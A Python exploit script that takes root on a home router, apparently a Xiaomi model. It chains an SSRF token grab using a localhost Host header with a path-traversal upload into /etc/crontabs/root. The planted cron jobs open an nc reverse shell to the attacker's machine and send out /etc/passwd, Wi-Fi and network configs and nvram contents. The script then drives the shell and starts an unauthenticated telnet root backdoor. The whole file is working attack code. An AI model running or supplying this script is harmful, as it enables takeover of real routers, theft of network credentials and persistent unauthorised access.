#!/usr/bin/env python3
"""RD05 root shell via authed file-write -> /etc/crontabs/root -> nc reverse shell.
Route A from DF jailbreak playbook. No /api/ hammering beyond one SSRF renew_token.
"""
import socket, json, time, subprocess, threading, os, sys

GW = "192.168.31.1"
MYIP = "192.168.31.120"
TOOLS = os.path.dirname(os.path.abspath(__file__))

def rawhttp(path, host="localhost", timeout=10):
    s = socket.socket(); s.settimeout(timeout); s.connect((GW, 80))
    s.sendall(("GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n" % (path, host)).encode())
    buf = b""
    while True:
        try: c = s.recv(65536)
        except Exception: break
        if not c: break
        buf += c
    s.close()
    head, body = (buf.split(b"\r\n\r\n", 1) + [b""])[:2] if b"\r\n\r\n" in buf else (buf, b"")
    return head, body

# 1. SSRF token (Host: localhost bypasses auth)
tok = None
for i in range(8):
    try:
        st, b = rawhttp("/cgi-bin/luci/api/xqsystem/renew_token?ip=127.0.0.1")
        tok = json.loads(b.decode("utf-8", "replace")).get("token")
    except Exception:
        tok = None
    if tok: break
    time.sleep(1.5)
print("[1] token=%s" % tok); sys.stdout.flush()
if not tok: sys.exit("no token")

# 2. payloads
XSH = ("#!/bin/sh\n"
       "rm -f /tmp/pp; mkfifo /tmp/pp\n"
       "nc %s 4444 0</tmp/pp | /bin/sh 2>&1 >/tmp/pp\n" % MYIP)
CRON = ("* * * * * /bin/sh /tmp/x.sh >/dev/null 2>&1\n"
        "* * * * * { echo ==id; id; echo ==passwd; cat /etc/passwd; "
        "echo ==wireless; cat /etc/config/wireless; echo ==network; cat /etc/config/network; "
        "echo ==ab; uci show ab.settings 2>/dev/null; echo ==data; ls -la /data; "
        "echo ==ps; ps w; echo ==nvram; nvram print 2>/dev/null | head -80; } >/tmp/dump.txt 2>&1\n"
        "* * * * * nc %s 4445 </tmp/dump.txt\n" % MYIP)
open(os.path.join(TOOLS, "_x.sh"), "w", newline="\n").write(XSH)
open(os.path.join(TOOLS, "_cronroot"), "w", newline="\n").write(CRON)

def upload(target, filerename, bodyfile):
    url = "http://%s/cgi-bin/upload?target=%s&file_rename=%s&backupType=x" % (
        GW, target, filerename)
    cp = subprocess.run(["curl", "-s", "-m", "15", "-X", "POST", "-F", "file=@%s" % bodyfile,
                         "-H", "User-Agent: Mozilla/5.0", url], capture_output=True, timeout=30)
    return cp.stdout[:150].decode("utf-8", "replace")

print("[2] upload x.sh:", upload("/tmp", "x.sh", os.path.join(TOOLS, "_x.sh")))
print("[2] upload crontabs/root:", upload("/tmp/../etc/crontabs", "root", os.path.join(TOOLS, "_cronroot")))
print("[2] upload spool backup:", upload("/tmp/../var/spool/cron/crontabs", "root", os.path.join(TOOLS, "_cronroot")))
sys.stdout.flush()

# 3. listeners: 4444 interactive shell, 4445 one-shot dump
LOOT = os.path.join(TOOLS, "loot_shell.txt")
open(LOOT, "wb").close()
shell_sock = [None]

def serve_shell():
    s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", 4444)); s.listen(1)
    c, addr = s.accept()
    print("[3] SHELL from %s" % (addr,)); sys.stdout.flush()
    shell_sock[0] = c

def serve_dump():
    s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", 4445)); s.listen(1)
    c, addr = s.accept()
    c.settimeout(8)
    data = b""
    try:
        while True:
            chunk = c.recv(65536)
            if not chunk: break
            data += chunk
    except Exception: pass
    open(LOOT, "wb").write(data)
    print("[3] DUMP %d bytes -> %s" % (len(data), LOOT)); sys.stdout.flush()

threading.Thread(target=serve_shell, daemon=True).start()
threading.Thread(target=serve_dump, daemon=True).start()

deadline = time.time() + 150
while time.time() < deadline and shell_sock[0] is None:
    time.sleep(1)

c = shell_sock[0]
if c is None:
    print("[!] no shell within 150s (crond may be off or path wrong)")
    sys.exit(1)

# 4. drive the shell
def send(cmd):
    c.sendall((cmd + "\n").encode())

cmds = ["id", "uname -a", "cat /etc/passwd", "cat /etc/config/wireless",
        "cat /etc/config/network", "uci show ab.settings 2>/dev/null || cat /etc/config/ab.settings 2>/dev/null",
        "ls -la /data", "ps w", "nvram print 2>/dev/null | head -60",
        "busybox telnetd -p 2323 -l /bin/sh &",
        "cat /proc/mounts | grep -E 'data|overlay'",
        "ls -la /data/other_scripts 2>/dev/null; ls -la /usr/share/xiaoqiang 2>/dev/null | head"]
out = b""
for cmd in cmds:
    send(cmd)
    time.sleep(1.2)
    c.settimeout(2)
    try:
        while True:
            chunk = c.recv(65536)
            if not chunk: break
            out += chunk
    except Exception: pass
open(LOOT, "ab").write(out)
print("[4] captured %d bytes of shell output" % len(out)); sys.stdout.flush()

# keep socket alive briefly for follow-up
c.settimeout(60)
try:
    while True:
        chunk = c.recv(65536)
        if not chunk: break
        sys.stdout.write(chunk.decode("utf-8", "replace"))
        open(LOOT, "ab").write(chunk)
except Exception: pass
print("[done] shell closed; loot at %s" % LOOT)
